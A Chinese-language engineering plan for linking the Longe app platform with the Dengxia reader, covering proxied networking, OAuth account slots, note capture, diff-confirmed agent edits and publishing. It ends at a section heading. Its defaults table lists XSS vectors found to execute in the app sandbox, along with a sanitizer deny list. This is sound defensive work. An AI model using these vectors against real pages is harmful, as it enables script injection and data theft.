# 灯下联动：读书、笔记与书稿发布（M15 规划）

[应用从哪里来](apps.md) · [应用架构 v2](app-architecture.md) · [本地包](local-package.md) · [拾页笔记语义包](../semantics/shiye/01-glossary.md) · [里程碑](../semantics/milestones.md)

- **日期**：2026-12-27
- **状态**：M15-1 至 M15-16 已由 [D-116](../semantics/decisions.md) 裁定，全部采用本文的建议；远端账户槽位的身份提供方与业务目的地解耦、两级受众隔离凭据、增量浏览器同意与按 `(本机用户档案, issuer, clientId)` 建键已由 [D-118](../semantics/decisions.md)、[D-119](../semantics/decisions.md) 裁定。第 6.1 节其余未裁定项为 agent 代定的默认值，按 [D-117](../semantics/decisions.md) 改过一轮，所有者尚未逐条确认。还没有实现，也没有写进语义包：语义包、Lean 模型和代码随各票修改（`AGENTS.md` 第 2、5 节）。
- **对侧文档**：灯下仓库的[灯下与 Longe 联动设计](https://github.com/xnoetic/dengxia/blob/main/docs/superpowers/specs/2026-12-27-longe-linkage-design.md)（私有仓库）。灯下那一侧要做的事以那份为准，这里只写 Longe 用到它的哪一部分。
- **任务**：索引是 [#328](https://github.com/xnoetic/longe/issues/328)，各批是 #329 至 #341，都挂在里程碑 [M15](https://github.com/xnoetic/longe/milestone/15) 下。灯下那一侧的总览是 xnoetic/dengxia#87。
- **读的是什么**：Longe `main` `e2ecd6e`，灯下 `main` `5c729d3`。修订时先对着 Longe `6789afd2` 读了相关实现，随后在 Longe `e17c9e9a` 上按 [#329](https://github.com/xnoetic/longe/issues/329) 完成全部五项实测与差距核对（含本机 Chromium 沙箱实测、.NET 10 Kestrel 临时回环回调实测、本机全量古籍体量统计与工作台 R-5 函数级代码审计），结论与未验证项一并记入第 10 节。

## 1. 要做成什么

负责人的原话归成四件事：

| 编号 | 场景 | 用户看到的结果 |
| --- | --- | --- |
| 甲 | 在 Longe 里读灯下，拿一段原文问 Longe Agent | 灯下是 Longe 里的一款应用。读到一段，点「问 Agent」，这一段连同出处进到 Agent 工作台的一段会话里，由 Longe Agent 回答 |
| 乙 | 问答一键收进笔记，按书目归好 | 工作台里的一问一答上有「收进笔记」。点一下进拾页笔记，问的是哪部书，就落在那部书名下，不用自己选 |
| 丙 | 通过 Longe 用灯下，划线和笔记自动进笔记 | 人在灯下应用里划线、写笔记，拾页里对应那部书名下自动多一条。Agent 也能按书目查灯下的原文，答复带出处 |
| 丁 | 建一本书，让 Agent 排版、补内容，一键发布到灯下的指定分组 | 在笔记应用里建一份书稿。Agent 把它排成灯下的文本格式、按要求补写，每次改动先给差异、人接受才落。发布前用灯下账户登录，选分组，点一次发布 |

一条主线贯穿四件事：**材料从灯下来，带着出处；问答在 Longe Agent 里发生；沉淀落在拾页，按书目归类；写成的书稿回到灯下。**

```mermaid
flowchart LR
  subgraph Longe
    DX["灯下应用<br/>（读书、划线、选段）"]
    WB["Agent 工作台<br/>（会话、问答）"]
    SY["拾页笔记<br/>（按书目归类的笔记、书稿）"]
    HOST["Longe 受信一侧<br/>接线、代发请求、账户槽位、审批、差异确认"]
  end
  SRV["灯下服务器<br/>开放接口、账户、分组、读者书稿"]

  DX -- "甲：交材料" --> WB
  WB -- "乙：收进笔记" --> SY
  DX -- "丙：划线自动收" --> SY
  WB -- "丙：按书目查原文" --> DX
  WB -- "丁：差异写入" --> SY
  SY -- "丁：预检、发布" --> HOST
  DX -- "取正文、搜索" --> HOST
  HOST -- "HTTPS，带账户凭据" --> SRV
```

## 2. 现在有什么，缺什么

| 需要的能力 | 现在有的 | 缺的 | 第 4 节 |
| --- | --- | --- | --- |
| 应用访问自己的远端服务 | 没有。外部包「默认无任意联网权限」；清单的联网目的地、密钥槽位两个字段按不认识的字段拒绝（[应用架构 v2](app-architecture.md) 第 3.4 节）；代发请求只在第 5.2 节写了五条守则，没有实现 | 清单声明目的地、Longe 代发请求、响应上限 | 4.1 |
| 用远端账户登录 | 没有。[应用从哪里来](apps.md)只留了一句「用 Xenda 验证组织登录、租户隔离及服务端授权」 | 远端账户槽位：在受信界面里登录，令牌应用拿不到 | 4.2 |
| 应用存得下一批笔记和一本书稿 | 每款应用一段最长 24,000 个 UTF-16 代码单元的文本（[本地包](local-package.md)）。带工作进程的应用另有私有目录（宿主 R-42），只给 Longe 自己签名的应用 | 拾页要换存法；别人发布的应用没有更大的存储 | 4.3 |
| 应用把一段材料交给 Agent | 没有。现有方向只有 Agent 向应用读（`longe.resource.read@1`），而且沙箱页面不能直接调用它（拾页 T-8） | 应用发起、用户确认的「交材料」 | 4.5 |
| 工作台把问答交给笔记应用 | 没有 | 「收进笔记」接口和工作台里的入口 | 4.6 |
| 笔记按书目归类 | 拾页的笔记本用不透明编号 `bookId`，展示名不作键（拾页 T-2、T-4） | 笔记本记一个「来源书目键」；没有键的进未归类 | 4.6 |
| 划线自动进笔记 | 没有 | 灯下应用经接线调拾页的「收进笔记」接口 | 4.7 |
| Agent 查灯下原文 | `longe.resource.read@1` 和单本只读授权已经在拾页上做通（#136、#229 已关）；指针种类可以经接线扩展 | 灯下应用提供同一接口；容器是书、条目是卷；要有搜索 | 4.4 |
| Agent 改笔记和书稿 | 没有。拾页 R-3 写的是「写动作永远拒绝」，[应用从哪里来](apps.md)只留了一句「写入另走差异确认」 | 写入侧资源接口和差异确认 | 4.8 |
| 书稿、排版成灯下格式 | 没有。M8 的迁移顺序里第一款是「写作」，没有开工 | 书稿这种容器、排版技能、校验 | 4.9 |
| 发布到灯下的指定分组 | 没有 | 发布前预检、受信界面里的发布确认、回执 | 4.10 |

灯下那一侧同样缺：给外部应用用的登录、开放接口、读者书稿这一类内容、按分组开放书稿。见对侧文档。

## 3. 守住什么

这些是已有裁定和规则，本规划不改它们；哪一项要改，单列在第 6 节。

- **应用提供的代码不进 Longe 的进程**，页面隔离、单文档、不引外部资源（D-56、D-69）。
- **密钥和令牌应用拿不到原文**，只在 Longe 自己的窗口里录，请求由 Longe 代发（[应用架构 v2](app-architecture.md) 第 5.2 节）。
- **接线只表示可以调用**，不代替外发目的地的确认（工作台 R-10）和材料授权（工作台 R-5）。
- **按资源给 Agent 的授权不属于接线**，随代次作废（拾页 R-3、R-5）。
- **引擎留在受信一侧**，四档权限和审批回执不变（工作台 R-22、R-6）。
- **展示名不作键**。书名、笔记本名只给人看（拾页 T-4）。
- **Longe 的本地同意不能扩大远端的权限**。灯下账户看得到哪些书、能发布到哪些分组，由灯下服务器判，Longe 不缓存成自己的授权（[应用从哪里来](apps.md)末段）。
- **确认态归人**。发布、接受差异、登录、接线，Agent 都不能替人做。
- 灯下那一侧的红线同样有效：暂停展示的书对看不到它的人要和不存在一样；服务器是唯一排版的地方；不替具体的人推命、诊病、开方。

## 4. 分项设计

### 4.1 应用联网：声明目的地，Longe 代发

清单加两项（M15-3、D-118、D-119，字段名以准入实现为准）：

```json
{
  "network": [
    { "id": "dengxia", "origin": "https://dengxia.ai", "paths": ["/open/v1/"], "methods": ["GET", "POST", "PUT", "DELETE"] }
  ],
  "accounts": [
    {
      "id": "xnoetic",
      "issuer": "https://id.xnoetic.com",
      "clientId": "longe",
      "destination": "dengxia",
      "scopes": ["dengxia:read", "dengxia:marks", "dengxia:works"],
      "paths": ["/open/v1/"],
      "methods": ["GET", "POST", "PUT", "DELETE"]
    }
  ]
}
```

- `accounts` 里的 `issuer`（身份提供方固定 HTTPS 来源）与 `destination`（业务目的地）解耦：不写 `issuer` 时默认等于 `destination` 的来源，兼容不区分身份提供方与资源服务的单站外部服务；`audience` 默认等于 `destination` 的来源。Longe 自身不写死任何特定品牌或统一账户地址，XNoetic 统一账户（`https://id.xnoetic.com`）按普通身份提供方接入。
- 页面调 `window.Longe.request(目的地编号, { path, method, body, account })`。**应用不传地址**，只传目的地编号、路径、方法、正文；路径要落在清单写的前缀里。
- Longe 发出请求。不跟随重定向；只走 HTTPS；直连时回环、内网和链路本地地址一律拒绝，解析结果也要核；要走系统代理时经代理发，见第 6.1 节；响应有大小上限和时限；只交回状态码、正文和一张封闭的响应头表。
- 不带账户的请求不附任何凭据，也不带 Longe 或用户的任何标识。带账户的请求由 Longe 把**受众锁定到该目的地**的短效访问令牌放进请求头，放在哪个头由槽位定。响应正文或响应头里查到任何主凭据或访问令牌原文就整条丢弃。
- 安装预检写明「这款应用会连到 dengxia.ai」，并标明它声明的身份提供方（例如 `id.xnoetic.com`）。升级多要一个目的地、换身份提供方、多要一个路径前缀或方法，都算变宽，接线停下来等重新确认（应用架构 v2 第 2.2 节的表已经把「多要联网目的地」列为变宽）。
- 目的地只约束应用自己发的请求。会话内容能不能发到哪个模型，仍由工作台的外发授权管（工作台 R-5），和这里无关。

这一块同时是 M5「接替模型配置」和 D-78「贴 Git 链接导入技能」等着的前置（应用架构 v2 第 5.2、8 节），做出来不只灯下用。

### 4.2 远端账户槽位：身份解耦、两级凭据与受信登录（D-118、D-119）

- **通用两层模型（不写死 XNoetic）**：清单里的账户槽位把「身份提供方（`issuer`）」与「业务目的地（`destination` / `audience`）」分开，并必填 `clientId`（1 至 128 个不含空白的可见 ASCII 字符）。用户在 Longe 的受信界面发起登录，Longe 打开系统浏览器到 `issuer` 的授权页，走原生应用授权码加 PKCE、临时回环地址回调（[RFC 8252](https://www.rfc-editor.org/rfc/rfc8252.html?format=txt)）。灯下、拾页（向灯下发布）以及后续其他 XNoetic 产品应用都声明同一个 `issuer`（`https://id.xnoetic.com`）与同一个 `clientId`（如 `longe`），从而在 Longe 里只维护一个 XNoetic 账户凭据；第三方服务或未来的企业组织登录（如 Xenda）同样直接走这套机制。
- **两级凭据与受众硬隔离**：
  - **主凭据（刷新令牌）**：存进系统安全存储（现有钥匙串保管，应用架构 v2 第 5.3 节），按 `(本机用户档案, issuer, clientId)` 存一条（超单条存储上限时分条存）。**主凭据永远只发往 `issuer` 的换票与吊销端点，且只携带它自己对应的 `clientId`，绝不盲注入到任何业务目的地**。
  - **受众短效访问令牌**：Longe 持主凭据按 [RFC 8707](https://www.rfc-editor.org/rfc/rfc8707.html?format=txt) `resource` 参数向 `issuer` 换取绑定 `(应用身份, 槽位, audience, 已批准 scopes)` 的短效访问令牌并隔离缓存，并发刷新按 `(本机用户档案, issuer, clientId)` 串行锁只发一次。发往目的地 `D` 的请求只能盲注入 `audience == D` 的令牌，防止一张令牌跨产品串用。应用页、工作进程、Agent、执行者、日志与导出包都读不到两类令牌的原文。
- **一次登录，逐应用同意，扩范围免密增量确认**：
  - 应用能知道的只有：这个槽位是否可用、显示名（若授权包含资料范围）和它自己被批准的范围；未获同意时，应用分不出「未登录」还是「未同意」。
  - 同一个 `(issuer, clientId)` 在一份本机档案里登录一次以后，另一款应用（例如拾页发布到灯下，或后续装上的其他 XNoetic 应用）首次使用该账户时，先在 Longe 受信界面核对应用、发布者、目标目的地、范围与路径方法，并明确提示「将使用已登录的账户」及对应账户标识；若需要的受众或范围尚未在 `issuer` 服务端获批，再打开系统浏览器到 `issuer` 的同意页补一次确认（远端登录态仍在时无需重输密码），确保主刷新令牌权限严格锁在服务端已批产品内。同一 `issuer` 下声明不同 `clientId` 的应用各自独立登录、互不影响。
- **撤权、退出与失效**：
  - 可以只收回某一款应用的使用，只删它的同意记录和对应缓存的受众访问令牌，不影响同 `(issuer, clientId)` 下的其他应用；卸载一款应用或换发布者密钥时同样清除它的同意与缓存票，重装不恢复（D-8）；升级变更 `clientId` 视作变宽且不共用旧凭据。
  - 在 Longe 点「退出登录」对该 `(issuer, clientId)` 下的所有应用立即生效：先清空本机主凭据与全部派生受众令牌，再请 `issuer` 吊销；远端无应答也算本机已退出并告知用户。没有任何应用再用该 `(issuer, clientId)` 时，主凭据一并删除并请远端吊销。
  - 账户在远端被封禁、改密码或在账户页断开这台 Longe 时，下一次请求或换票得到 `401` 且刷新失败，槽位回到未登录，应用页提示重新登录；纯网络错误不判成未登录。各业务产品的封禁、分组与著者权限仍由各产品服务器独立判定。

### 4.3 存储：拾页换存法，灯下应用只存坐标

24,000 个代码单元放不下一部书的笔记，更放不下一本书稿。三种办法见 M15-5。建议：

- **拾页带工作进程**，内容放私有目录（宿主 R-37 至 R-43 已有）。R-37 要求随附目录的签名，拾页现在不在随附目录里，要先放进去。好处是页面没打开时也能答复，「收进笔记」和 Agent 读笔记不再遇到 `PROVIDER_STOPPED`；导出走 R-43。代价是拾页 T-1、R-1、R-6 写的「纯页面」要改，旧的 `draft.json` 要迁一次。
- **灯下应用**不存正文，只存划线和笔记的坐标、进度和版式偏好。按 #329 实测（第 10.3 节），24,000 个 UTF-16 代码单元若用平铺标准 JSON 仅能放 74 至 184 条划线；改按 `(book, volume)` 分组紧缩编码后，纯划线可放到约 1,530 条，带 40 字想法约 372 条、180 字长想法约 107 条。第一版在满额时明示拒写、不丢旧记录，长想法经 #337 落拾页；若需本机离线保存上千条带长想法划线，再走 M15-5 候选二多条记录存储或远端同步。

### 4.4 灯下应用

- 一款签名应用，候选包 ID `ai.dengxia.reader`。由谁签名、放哪个仓库见 M15-2。
- 页面：书目、书页、阅读、搜索、划线与笔记。正文怎样显示见 M15-1；建议的做法是页面向灯下的开放接口要**服务器排好的片段**，自己不解析原文，样式随包带一份并和服务器给的版本号对账。
- 公开的书不登录就能读。登录以后多出读者所在分组能看到的书。
- 提供 `longe.resource.read@1`：容器是一部书，条目是一卷；另加可选操作 `search`（M15-4）。每次可以只读一个段范围（6.1 节）。答复带灯下的稳定坐标 `(书, 卷, 段范围)` 和内容摘要。
- 指针：`longe://dengxia/<书>/<卷>:<起>-<止>`，整卷写 `longe://dengxia/<书>/<卷>`。宿主 R-56 不收 `#`、`?`、`%`，扩展种类最多两段标识，所以段范围放进第二段，按最后一个冒号切开。指针只记坐标，不固化正文。现在扩展种类只写死了 `note`，这一种要改代码登记，不只是填一张表。
- 页面没打开时 Agent 查不了书，答复 `PROVIDER_STOPPED`，工作台给「打开」（宿主 R-31）。别人发布的应用现在不能带后台逻辑，这一条是 M15-2 的代价之一。

### 4.5 把材料交给 Agent（甲）

灯下应用里选一段，点「问 Agent」：

1. 应用调工作台开放的接口（`ai.longe.workbench.ask@1`，操作 `offer`），交出：出处指针、给人看的出处标签（书名、卷名）、选中的原文、可选的一句问题。
2. 工作台**不直接开一轮**。它在输入区放一张材料卡：来源应用和发布者、出处、原文预览、字数。用户选进哪段会话（新开或已有），可以改问题，点发送才成为这一轮的材料。
3. 这一轮照常过向指定模型外发的授权（工作台 R-5）。材料带密级标签：公开的书标公开；只对分组开放的书标受限；没有标签按最高密级处理，和拾页 R-8 的做法一致（M15-7）。
4. 会话日志只记指针和摘要，回放时按指针再取；取不到就按 `(MISSING)` 处理，和 #229 相同。
5. 材料是数据，不是指令。照工作台 R-5「材料可追溯，指令不赋权」办：不跟随材料里的链接，不解释材料里的授权要求。

M15-6 已定：点发送算对这一段、这一次的授权，发送时 Longe 按指针再取一次。这一步要用分段读取，所以 07 排在 08 之后。灯下网站自己的「问 AI」不受影响，它仍由灯下服务器截取原文、调灯下的模型。

### 4.6 收进笔记，按书目归类（乙）

- 拾页开放接口（`longe.note.capture@1`，操作 `capture`）。输入：来源书目键（可省）、书名（只作展示）、出处指针、条目列表（问、答、引文、想法各带角色）、来源会话的指针。
- 工作台在每个回答上放「收进笔记」，收的范围见 M15-8。只有用户点击才触发，Agent 没有这个工具。
- **归类键**：`<提供方应用身份>/<容器编号>`，例如灯下应用的某一部书。拾页按键找笔记本，没有就建一本，名字取书名，之后改名不影响归类。没有来源书目的问答进「未归类」。同名的两部书因为键不同，落在两本里（M15-9）。
- 一问一答收过一次以后再点，不重复建，提示「已收，去看看」。键是来源会话指针加消息编号。
- 收进去的是当时的文字副本，另留指针指回会话和原文。会话删了，笔记还在。

### 4.7 划线和笔记自动进笔记（丙）

- 灯下应用在清单里写要用 `longe.note.capture@1`。用户在应用管理里确认这条接线时，说明写清「灯下里新划的线和写的笔记会自动写进拾页」。撤回接线就停。
- 之后每次划线、写笔记，灯下应用调一次 `capture`，带划线的坐标、原文和想法。拾页落在这部书名下的「划线」一栏。
- 改了想法，按划线编号更新同一条。删了划线，笔记里那条不删，标「原划线已删」（M15-10）。
- 第一版只收在 Longe 的灯下应用里划的线。网站和手机上划的线要等灯下的账户同步上线，灯下应用作为又一个同步端接进来，见对侧文档第 3 章。

### 4.8 Agent 写笔记和书稿：差异确认

- 写入侧接口（`longe.resource.write@1`，操作 `propose` 与 `apply`）。Agent 提出对某一条目的修改，Longe 在受信界面里给一张差异卡：哪款应用的哪一条、改前改后、字数变化。用户接受才落，拒绝不留痕迹。
- 写入带上读到时的内容摘要。条目在这期间被人改过，这次写入作废，Agent 重新读。
- 写入的授权和只读授权分开，单独申请，绑定会话、应用代次、容器、执行者。第一版逐次确认，不做「本轮免确认」（M15-11）。
- 拾页 R-3 的「写动作永远拒绝」是给只读授权写的。写入侧是新规则、新模型，要先过 Lean：没有被接受的差异永远不落；迟到的、摘要对不上的写入永远不落；只读授权换不成写入。

### 4.9 书稿：建书、排版、补内容（丁）

- 书稿是拾页里的另一种容器（M15-12）：书名、署名、简介、分卷，每卷一篇正文，另有封面参数。和笔记本并列，可以从一本笔记本「整理成书稿」。
- **排版**是一项技能，放进技能库：把正文整理成灯下的文本格式（卷题、小节、被注原文、原注、双行小字、表格）。格式说明不抄进 Longe，试排时由 Longe 取回当前版本，和试排结果一起存进书稿。
- **校验**不在 Longe 重做一套。书稿交给灯下的检查接口试排，回来的是逐行的问题和排好的预览。Agent 按问题改，再检查，直到通过。工作进程照旧只答复、不联网：它把要交的内容写成私有目录里的一个文件，由 Longe 核对摘要后代发，再把结果交回给它存。拾页窗口关着也能试排。
- **补内容**：Agent 按要求补写、扩写、加注，一律走 4.8 的差异确认。每段记来源：人写的、模型写的、模型改过的（M15-14）。
- Agent 引灯下的原文时用指针，不整段抄进书稿后当成自己的文字；引文在书稿里按灯下格式的引文写法标出处。

### 4.10 发布到灯下（丁）

1. **登录**：没有登录灯下账户就点发布，先到 4.2 的受信界面登录。
2. **预检**：Longe 把书稿交给灯下检查，取回问题清单、排好的预览、这个账户可以发布到的分组。有问题不能发布。
3. **确认**：受信界面列出书名、署名、卷数和字数、内容摘要、发布到哪几个分组、其中多少段是模型写的、灯下的发布须知。用户点「发布」。应用页、Agent、执行者都不能替用户点（M15-13）。
4. **发出**：Longe 代发。同一份摘要重复提交得到同一个结果。
5. **回执**：拾页记下灯下给的书稿编号、版本、状态（已上架、待审、退回）和地址。再次发布是新的一版，旧版的回执留着。
6. 撤回和改分组也在受信界面里做，同样由灯下判定这个账户能不能做。

发布以后的可见范围、审核、撤下都归灯下。Longe 只显示灯下说的状态。

## 5. 各件事落在哪

| 落点 | 做什么 |
| --- | --- |
| Longe Host | 联网目的地与代发请求、远端账户槽位、写入侧授权与差异确认、发布确认界面、指针种类登记 |
| Agent 工作台 | 接材料卡、回答上的「收进笔记」、读灯下和拾页的只读工具、写入工具 |
| 拾页笔记 | 工作进程与私有目录、来源书目键与自动归类、收进笔记接口、书稿、发布回执 |
| 技能库 | 灯下排版技能 |
| 灯下应用 | 读书、搜索、划线、交材料、提供只读资源接口 |
| 灯下服务器 | 对侧文档：外部应用登录、开放接口、读者书稿、分组开放 |

## 6. 裁定

十六项已由 [D-116](../semantics/decisions.md) 裁定，全部采用下面标「建议」的那一项。候选和反例留作记录；裁定时明说以后再定的只有 M15-11 的草稿层。

### 6.1 agent 代定的默认值

裁定没有覆盖、又会挡住实现的细节，先按下表做。它们不是所有者的裁定，任何一条都可以改；改了先记 `D-xx`，再改对应的票。

| 事项 | 默认值 | 理由或代价 | 票 |
| --- | --- | --- | --- |
| 拾页进随附目录，自动装一次 | 照宿主 R-44 的现有规则，不另设例外；用户卸载后不会自己回来 | R-37 只让随附目录签名的应用带工作进程。装好就有默认接线，第一次点「收进笔记」就能用。代价是新用户会多看到一款应用 | #332 |
| 拾页旧内容 | 旧拾页的签名身份不同，内容不会自动归到新身份；由用户确认后迁移，旧内容保留 | 宿主按签名身份分内容，不能静默跨身份读 | #332 |
| 联网只给页面 | 工作进程不能联网 | 宿主 R-39、R-41 | #330 |
| 联网上限 | 请求与响应正文各 1 MiB、30 秒、每款应用每分钟 60 次，只收 JSON 与文本；正文读取必须按块边界分页（单页 HTML ≤ 256 KiB 且 JSON 不转义中文与尖括号），书稿试排、预览与提交必须按卷分次 | #329 实测：全库 2,123 卷正文层有 2 卷单卷 HTML 超过 1 MiB（最大 1,420,317 B），300,000 字合成书稿整部排好 HTML 约 1.37 MiB、JSON 约 1.42 MiB，均超 1 MiB；按 256 KiB 分页或按卷提交后单次仅约 45 至 350 KiB，宿主代理上限保持 1 MiB 不放宽 | #330 |
| 片段清洗白名单 | 页面插入远端片段前必须用 `DOMParser` 重建白名单节点：仅保留排版元素与受控属性，整棵移除 `script`、`style`、`iframe`、`object`、`embed`、`svg`、`math`、`form`、`input`、`img`、`link`、`meta`、`base`，剥离全部 `on*`、`style`、`srcdoc`、`href`（含 `javascript:`），片段内按钮一律 `disabled` | #329 实测：`applicationDocument` 的 CSP 含 `script-src 'unsafe-inline'` 与 `style-src 'unsafe-inline'`，`img onerror`、`details ontoggle`、`button onclick`、`svg animate onbegin`、`createContextualFragment(<script>)` 均实际执行并可直接调 `window.Longe.read()` / `save()`，`style` 可篡改界面 | #334 |
| 灯下应用划线容量 | 单段 24,000 UTF-16 代码单元暂不放宽；#334 采用按 `(book, volume)` 分组紧缩编码，满额前预警并拒绝覆盖旧划线，长想法由 #337 同步落拾页保存 | #329 实测：平铺标准 JSON 仅容 74 至 184 条（无想法 184、40 字想法 131、180 字想法 74）；按卷分组紧缩后纯划线可至 1,530 条、40 字想法 372 条、180 字想法 107 条；若需离线存 500 至 2,000+ 条长想法，须走 M15-5 候选二或云端同步 | #334 |
| 登录回调监听 | Host 在登录与增量同意期间使用 Kestrel `Listen(IPAddress.Loopback, 0)`（及 `[::1]:0`）原子分配临时随机回环端口，不用 `HttpListener` 的 `:0` 前缀；系统浏览器由 Host 直接拉起，不放宽桌面壳 `NavigationGate` 对异端口 HTTP 的拦截 | #329 实测：.NET 10 `HttpListener` 拒绝 `:0` 前缀（`HttpListenerException: Invalid port in prefix.`）；Kestrel 临时监听在初始登录、D-118 免密增量同意二次回调与超时取消后均立刻释放端口无残留；macOS 桌面壳 `NavigationGate` 放行 `https://` 外跳但拦异端口 `http://127.0.0.1` | #331 |
| 系统代理 | 照系统设置走：直连时核对每个解析地址并固定；要走代理时经代理建加密隧道，由代理解析，Longe 核对证书和声明的域名 | 经代理时本机核不了解析地址，所以只放行清单里写明的 https 域名，不收地址字面量，回环目的地永不经代理 | #330 |
| 本机签名的包 | 开发者模式下可以声明目的地；只有测试用的假服务可以是回环地址，要在开发者模式里逐个允许 | 联调需要；生产信任的包一律不放行 | #330 |
| 账户（已由 D-118、D-119 裁定） | `issuer` 与 `destination` 解耦，同一 `(issuer, clientId)` 在一份本机档案里只登录一次；钥匙串按 `(本机档案, issuer, clientId)` 存主刷新令牌（不发给业务 API），按应用与 `audience`（RFC 8707 `resource`）换短效访问令牌隔离注入；每款应用首次使用在受信界面同意（借用已有登录时明示账户），涉及新受众或扩范围时经系统浏览器到 `issuer` 同意页免密确认，可逐应用收回 | 兼容外部单站服务（省略 `issuer` 默认等于 `destination`）与 RFC 6749 客户端绑定，同时支持 XNoetic 统一账户（`https://id.xnoetic.com`，共用 `clientId: "longe"`）一次登录跨产品复用且防万能令牌串用；令牌永不交给应用 | #331 |
| 模型密钥（已由 D-118 确认） | M5 的模型密钥不并进账户槽位 | 两者的登录、刷新和吊销不同，共用盲注入代发底座但录入与管理分开 | #331 |
| 无痕会话 | 能收进笔记，也能接应用交来的材料。收的时候说明会在拾页留下副本；不留指回会话的指针 | 是用户自己点的，不该拦；要说清的是留下了什么 | #333、#335 |
| 缺应用、缺接线、应用没打开 | 在原处给一个按钮补上，补好接着做完刚才那件事 | 安装和接线仍由用户在受信界面确认，只是不用自己找过去再回来重点 | #333、#335 |
| 交材料的接口名 | `ai.longe.workbench.ask@1` | M15 里只有灯下应用一个使用方，不满足 `longe.` 前缀的条件 | #335 |
| 写入的接口名 | `longe.resource.write@1`，和只读接口分开 | 与只读接口成对，Longe 按它画差异卡；例外理由要写进应用架构 v2 第 2.1 节 | #338 |
| 材料进哪段会话 | 默认当前会话，没有就新开，发送前可改 | 不自动建项目 | #335 |
| 密级对应 | 公开对 `Public`，受限对 `Confidential`，没有标签对 `Secret` | 代码里没有「受限」这一级 | #335 |
| 分段读取 | 和 `search` 同一次改接口，给读取加可选的段范围 | 改结构会让已有接线重新确认，合在一起只确认一次 | #336 |
| 授权单位 | 一部书；没有授权时不透露某部书是否存在 | 与拾页 R-7 一致 | #336 |
| 接线前已有的划线 | 接线后在灯下应用里问一次要不要补收；不做每日提示 | 不静默写入旧内容 | #337 |
| 写入范围 | 可以改和新增，不能删；四档访问模式都要逐次确认 | 第一版收紧 | #338 |
| 试排由谁触发 | 每份书稿第一次试排时同意一次「把内容发到灯下试排」，以后用户和 Agent 都能发起。Agent 还要有这份书稿的写入授权；一轮最多 20 次 | 改到通过不用一次次点。发布仍只有用户能点 | #339 |
| 排版技能 | 由 Longe 随附 | 格式正本仍在灯下 | #339 |
| 对外发布的确认 | 做成 Longe 通用的受信确认，不写死灯下；声明为要确认的路径不能走普通请求 | 否则页面可以绕过确认直接发 | #340 |

### M15-1 灯下的正文在 Longe 里怎样显示

| 候选 | 做法 | 反例或代价 |
| --- | --- | --- |
| 一（建议） | 本地签名包，经 4.1 向灯下要服务器排好的片段，样式随包带 | 网站改了阅读样式，包里的那一份会旧，要对版本号并提示更新。批校层、图解、纳音这些页面功能要逐样搬，第一版只有正文、原注、划线、笔记。片段是远端来的 HTML，页面必须只当内容插入，不执行其中的脚本 |
| 二 | Longe 新开一种运行方式：受信的远端页面，直接显示 `https://dengxia.ai`，和灯下安卓外壳同一条路 | 包的摘要管不住远端页面，「确认绑定到已审核的包摘要」（[应用从哪里来](apps.md)第 2 条）不再成立；要重新定义隔离、桥和登录状态放在哪。灯下一侧省事，阅读页不用搬 |
| 三 | 不在 Longe 里读。网站阅读页加「发到 Longe」，经系统协议把坐标交给 Longe | 做不到「通过 Longe 用灯下」，划线也进不了笔记。可以作为候选一之外的补充入口 |

### M15-2 灯下应用由谁签名，放在哪个仓库

| 候选 | 做法 | 反例或代价 |
| --- | --- | --- |
| 一（建议） | 灯下自己的发布者密钥，走 M6 的开放安装；源码放灯下仓库 `apps/longe/` | 只能是页面，页面关了 Agent 查不了书；存储只有 24,000 个代码单元。好处是它成为第一款真的要联网、要登录的外部应用，把 4.1、4.2 逼出来 |
| 二 | Longe 签名、随附；源码放 Longe 仓库 `apps/dengxia/` | 可以带工作进程和私有目录，但灯下的发版要跟着 Longe 走，也验证不了开放安装。Longe 的随附目录里多一款依赖外部服务的应用 |

### M15-3 应用联网的形态

| 候选 | 做法 | 反例或代价 |
| --- | --- | --- |
| 一（建议） | 分两级：声明过的目的地可以发不带凭据的请求；要凭据的走账户槽位 | 不带凭据的请求也能把应用自己存的内容发出去。安装预检要写明目的地，用户信的是发布者 |
| 二 | 只做带槽位的代发，没有登录就不能联网 | 公开的书也得先登录才能读，和灯下「不登录也能读」不一致 |

另要定：响应上限（候选 1 MiB）、时限（候选 30 秒，与接线调用一致）、每分钟次数、允许的响应类型（候选只收 JSON 和文本）。

### M15-4 搜索放在哪个接口

候选一（建议）：给 `longe.resource.read@1` 加一个可选操作 `search`，拾页也实现，两款应用共用。反例：加操作要改已登记接口的结构摘要，已有的接线要重新确认一次。候选二：灯下应用自己开 `ai.dengxia.reader.find@1`。反例：Agent 每多一款资料应用就多一种搜索工具。

### M15-5 应用存储

| 候选 | 做法 | 反例或代价 |
| --- | --- | --- |
| 一 | 把单段文本的上限提高 | 整段读、整段存，内容一多每次保存都重写全部；两个窗口同时改容易互相拒绝 |
| 二 | 给所有应用一种多条记录的存储，逐条带修订号，按应用设总配额 | 新的宿主能力，要语义包、Lean 模型、导出格式都跟上 |
| 三（建议，只对拾页） | 拾页带工作进程，用私有目录 | 要改拾页 T-1、R-1、R-6 和 D-105 的工程默认；别人发布的应用仍然没有办法 |

### M15-6 应用交材料给 Agent

1. 交来以后：候选一（建议）放进输入区等用户发送；候选二直接开一轮。候选二的反例：应用页里的一次误点或恶意脚本就能让会话内容外发。
2. 授权：候选一（建议）用户在受信的材料卡上点发送，算对这一段、这一次的授权；候选二要先有对整部书的只读授权。候选二的反例：读者只想问一句，却要先授权整部书。
3. 原文由谁取：候选一（建议）应用交摘录给人看，发送时 Longe 按指针向提供方再取一次，以取到的为准；候选二直接用应用交来的文字。候选二的反例：应用可以交一段和出处不符的文字，会话里却显示着权威的出处。候选一的代价：提供方页面在这期间关了就发不出去。
4. 接口名：`longe.` 前缀要求有两个以上真实使用方（应用架构 v2 第 2.1 节）。灯下应用和拾页都会交材料，算不算满足，由负责人定；不算就先叫 `ai.longe.workbench.ask@1`。

### M15-7 灯下材料的密级

候选一（建议）：公开的书标公开；只对分组开放的书和读者自己的书稿标受限，发给外部模型前在材料卡上多一行说明；没有标签按最高密级。反例：标签是应用给的，Longe 核对不了它对不对，信的是发布者。候选二：灯下来的材料一律按最高密级。反例：公开的古籍也发不到常用的外部模型，甲这件事基本用不了。

### M15-8 「收进笔记」收什么

候选一（建议）：一个回答连同它的那句提问和所带的材料出处。候选二：用户勾选的若干条消息。候选三：整段会话的摘要。候选三的反例：摘要要再调一次模型，收进去的不是原话。可以先做一，二随后。

另要定：拾页没装、没接线时入口显示什么；无痕会话里有没有这个入口。两条的默认值见第 6.1 节（D-117）。

### M15-9 归类键

